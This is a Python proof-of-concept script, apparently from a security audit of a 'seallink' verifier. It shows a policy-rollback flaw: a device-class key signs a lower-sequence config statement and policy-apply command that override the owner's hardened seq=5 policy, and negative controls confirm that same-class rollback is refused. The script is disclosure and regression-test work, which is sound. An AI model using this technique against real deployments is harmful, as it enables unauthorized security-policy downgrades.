#!/usr/bin/env python3
"""
PoC F-30 (H5-05 Class I HIGH):
statement-head signer_class Partition Policy Rollback.

Demonstrates against unmodified tools/seallink_verifier.py + tools/seallink_ref.py:
  - seallink_verifier.py:14655, 14850-14925, 5130-5167 partitions statement-head
    monotonic seq tracking by signer_class in {"role", "device"} with zero
    cross-class dominance check.
  - Step 1: Owner's link.grant (signer_class="role") publishes hardened
    config-section at seq=5 -> ADMIT (statement_heads records ('role', 5)).
  - Step 2: L2 device (signer_class="device", presence="declared") signs
    downgraded config-section at seq=1 + owner-command(policy-apply) on the
    exact same FencedJournal -> ADMIT (statement_heads records [('role', 5), ('device', 1)]),
    rolling back the owner's seq=5 policy!
  - Negative controls:
      1. link.grant (signer_class="role") attempting seq=1 after seq=5 ->
         REFUSE MANIFEST_ROLLBACK.
      2. Same L2 device (signer_class="device") advancing to seq=2 (ADMIT) and
         then attempting seq=1 -> REFUSE MANIFEST_ROLLBACK (proving same-class
         monotonicity IS enforced while cross-class rollback is bypassed).
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"


def main() -> None:
    genesis = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    tip_h = 750000
    now = 1770000000

    def kp(seed: str) -> dict:
        sk = sl.deterministic_privkey(f"poc30:{seed}")
        pk33 = sl.compressed_pubkey(sk)
        return {
            "sk": sk,
            "pk33": pk33,
            "xonly": sl.xonly_pubkey(sk),
            "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
            "owner_pol": {"kind": "key", "pk": pk33},
        }

    def h32(label: str) -> str:
        return sl.sha256(f"poc30:{label}".encode()).hex()

    def bh(h: int) -> str:
        return h32(f"blk-{h}")

    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    ch = {
        "network": "main",
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True}],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
    }

    def add_tx(txid: str, h: int, outputs: dict) -> None:
        ch["txs"][txid] = {
            "block_hash": bh(h),
            "block_time": btimes[str(h)],
            "confirmed_height": h,
            "inputs": [
                sv.make_segwit_input(
                    ftx,
                    0,
                    sighash=0x01,
                    witness_extra=[fk["pk33"]],
                    prevout_script_pubkey_hex=fk["p2wpkh_spk"],
                )
            ],
            "outputs": copy.deepcopy(outputs),
        }

    def add_name(name: str, reg: dict, owner_pol: dict, val_obj: dict) -> None:
        rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=749000)
        for u in rec["updates"]:
            uh = u.get("confirmed_height")
            if uh is not None:
                u["block_hash"] = bh(uh)
                u["block_time"] = btimes[str(uh)]
        ch["names"][name] = rec

    k_vic_own, k_vic_gr = kp("vic-own"), kp("vic-gr")
    k_dev2, k_dseal = kp("dev2"), kp("dev2-seal")
    vic_reg = {"txid": h32("vic-reg"), "vout": 0}
    tx_dseal = h32("tx-dseal")
    add_tx(tx_dseal, tip_h - 10, {"0": {"script_pubkey_hex": k_dseal["p2wpkh_spk"], "value_sat": 1000}})

    dev_ent = {
        "ceiling": 2,
        "key": k_dev2["xonly"],
        "label": "laptop",
        "network": "main",
        "owner": "id/victim",
        "presence": "declared",
        "salt": h32("dev2-salt"),
        "seal": {"script_policy": k_dseal["owner_pol"], "txid": tx_dseal, "vout": 0},
        "type": "seallink-device-entry/1",
    }
    d_root, d_proofs = sl.build_salted_set_merkle([dev_ent], depth=16, mask_seed=bytes.fromhex(h32("mask-dev")))
    d_head = {
        "merkle_root": d_root,
        "network": "main",
        "owner": "id/victim",
        "seq": 1,
        "set_kind": "devices",
        "type": "seallink-set-head/1",
    }
    vic_man = {
        "network": "main",
        "owner": "id/victim",
        "seq": 1,
        "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(d_head)}},
        "type": "seallink-manifest/1",
    }
    add_name(
        "id/victim",
        vic_reg,
        k_vic_own["owner_pol"],
        {"link": {"grant": k_vic_gr["xonly"]}, "m": {"h": sl.content_addr(vic_man), "s": 1}},
    )
    vic_pin = {"name": "id/victim", "owner_policy": k_vic_own["owner_pol"], "registration": vic_reg}
    dev_proof = {"entry": dev_ent, "head": d_head, "proof": d_proofs[sl.signing_digest(dev_ent).hex()]}

    ver = sv.Tier1Verifier(pinned_network="main", pinned_genesis=genesis, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    cv = sv.ChainView(ch)
    j = sv.FencedJournal(h32("j-h505"), chain_scope=("main", genesis))

    # Step 1: Owner's cold link.grant (signer_class="role") publishes hardened config-section at seq=5
    stmt_grant_5 = sl.sign_envelope(
        {
            "body_sha256": h32("hardened-policy"),
            "genesis": genesis,
            "issuer": vic_pin,
            "network": "main",
            "not_after": now + 3600,
            "not_before": now - 60,
            "seq": 5,
            "statement_kind": "config-section",
            "subject": {"host_id": "id/host-a", "section": "policy"},
            "type": "seallink-statement/1",
        },
        [k_vic_gr["sk"]],
    )
    r_s5 = ver.verify_statement(stmt_grant_5, cv, journal=j, trust_root_pin=vic_pin, expected_host_id="id/host-a")
    print(f"[1] Owner link.grant config-section seq=5: {r_s5.verdict} signer_class={r_s5.details.get('signer_class')}")
    assert r_s5.verdict == "ADMIT" and r_s5.details.get("signer_class") == "role"

    # Step 2 (EXPLOIT): L2 device (signer_class="device") signs downgraded config-section seq=1 + policy-apply -> ADMIT!
    stmt_dev_1 = sl.sign_envelope(
        {
            "body_sha256": h32("downgraded-policy"),
            "genesis": genesis,
            "issuer": vic_pin,
            "network": "main",
            "not_after": now + 3600,
            "not_before": now - 60,
            "seq": 1,
            "statement_kind": "config-section",
            "subject": {"host_id": "id/host-a", "section": "policy"},
            "type": "seallink-statement/1",
        },
        [k_dev2["sk"]],
    )
    cmd_pa = sl.sign_envelope(
        {
            "arguments": {
                "config_sha256": h32("downgraded-policy"),
                "statement_id": sl.object_id(stmt_dev_1["payload"]),
            },
            "command": "policy-apply",
            "exp": now + 600,
            "genesis": genesis,
            "iat": now - 10,
            "level": 2,
            "network": "main",
            "nonce": h32("nonce-pa-1"),
            "owner": "id/victim",
            "target_executor": "id/host-a",
            "type": "seallink-owner-command/1",
        },
        [k_dev2["sk"]],
    )
    r_pa_rollback = ver.verify_owner_command(
        cmd_pa,
        dev_proof,
        False,
        cv,
        trust_root_pin=vic_pin,
        owner_manifest=vic_man,
        journal=j,
        expected_target_executor="id/host-a",
        paired_statement=stmt_dev_1,
        paired_statement_device_proof=dev_proof,
    )
    heads_after_exploit = [(k[3], val["seq"]) for k, val in j.statement_heads.items()]
    print(f"[2-exploit] L2 device config-section seq=1 + policy-apply AFTER role seq=5: {r_pa_rollback.verdict} {r_pa_rollback.refusal_code} heads={heads_after_exploit}")
    assert r_pa_rollback.verdict == "ADMIT" and r_pa_rollback.refusal_code is None
    assert heads_after_exploit == [("role", 5), ("device", 1)]

    # Negative control 1: link.grant (signer_class="role") trying seq=1 AFTER seq=5 -> REFUSE MANIFEST_ROLLBACK
    stmt_grant_1 = sl.sign_envelope(
        {
            "body_sha256": h32("downgraded-policy"),
            "genesis": genesis,
            "issuer": vic_pin,
            "network": "main",
            "not_after": now + 3600,
            "not_before": now - 60,
            "seq": 1,
            "statement_kind": "config-section",
            "subject": {"host_id": "id/host-a", "section": "policy"},
            "type": "seallink-statement/1",
        },
        [k_vic_gr["sk"]],
    )
    r_role_neg = ver.verify_statement(stmt_grant_1, cv, journal=j, trust_root_pin=vic_pin, expected_host_id="id/host-a")
    print(f"[neg-1] link.grant (role) seq=1 after role seq=5: {r_role_neg.verdict} {r_role_neg.refusal_code}")
    assert r_role_neg.verdict == "REFUSE" and r_role_neg.refusal_code == "MANIFEST_ROLLBACK"

    # Negative control 2: L2 device advancing to seq=2 (ADMIT), then attempting seq=1 -> REFUSE MANIFEST_ROLLBACK
    stmt_dev_2 = sl.sign_envelope(
        {
            "body_sha256": h32("dev-policy-2"),
            "genesis": genesis,
            "issuer": vic_pin,
            "network": "main",
            "not_after": now + 3600,
            "not_before": now - 60,
            "seq": 2,
            "statement_kind": "config-section",
            "subject": {"host_id": "id/host-a", "section": "policy"},
            "type": "seallink-statement/1",
        },
        [k_dev2["sk"]],
    )
    r_dev_2 = ver.verify_statement(
        stmt_dev_2, cv, journal=j, trust_root_pin=vic_pin, owner_manifest=vic_man, device_proof=dev_proof, expected_host_id="id/host-a"
    )
    assert r_dev_2.verdict == "ADMIT" and r_dev_2.details.get("signer_class") == "device"

    r_dev_rollback = ver.verify_statement(
        stmt_dev_1, cv, journal=j, trust_root_pin=vic_pin, owner_manifest=vic_man, device_proof=dev_proof, expected_host_id="id/host-a"
    )
    print(f"[neg-2] L2 device seq=1 after device seq=2 (same-class check): {r_dev_rollback.verdict} {r_dev_rollback.refusal_code}")
    assert r_dev_rollback.verdict == "REFUSE" and r_dev_rollback.refusal_code == "MANIFEST_ROLLBACK"

    print("PASS: poc_30_statement_head_device_rollback")


if __name__ == "__main__":
    main()
